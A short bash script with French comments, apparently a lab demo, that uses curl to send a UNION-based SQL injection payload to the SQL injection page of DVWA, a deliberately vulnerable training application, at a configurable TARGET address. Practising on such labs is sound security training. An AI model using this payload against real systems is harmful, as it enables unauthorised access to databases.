#!/bin/bash
# Simple curl demo to hit a DVWA endpoint — adaptez le paramètre vulnérable
: ${TARGET:?"TARGET variable not set (ex: http://localhost:8080)"}

# Exemple d'injection GET (selon param vulnérable)
curl -s -G "$TARGET/vulnerabilities/sqli/" --data-urlencode "id=' UNION SELECT NULL--" -o - | head -n 50

# Note: DVWA est souvent testé via l'interface web; adaptez selon la page vulnérable.
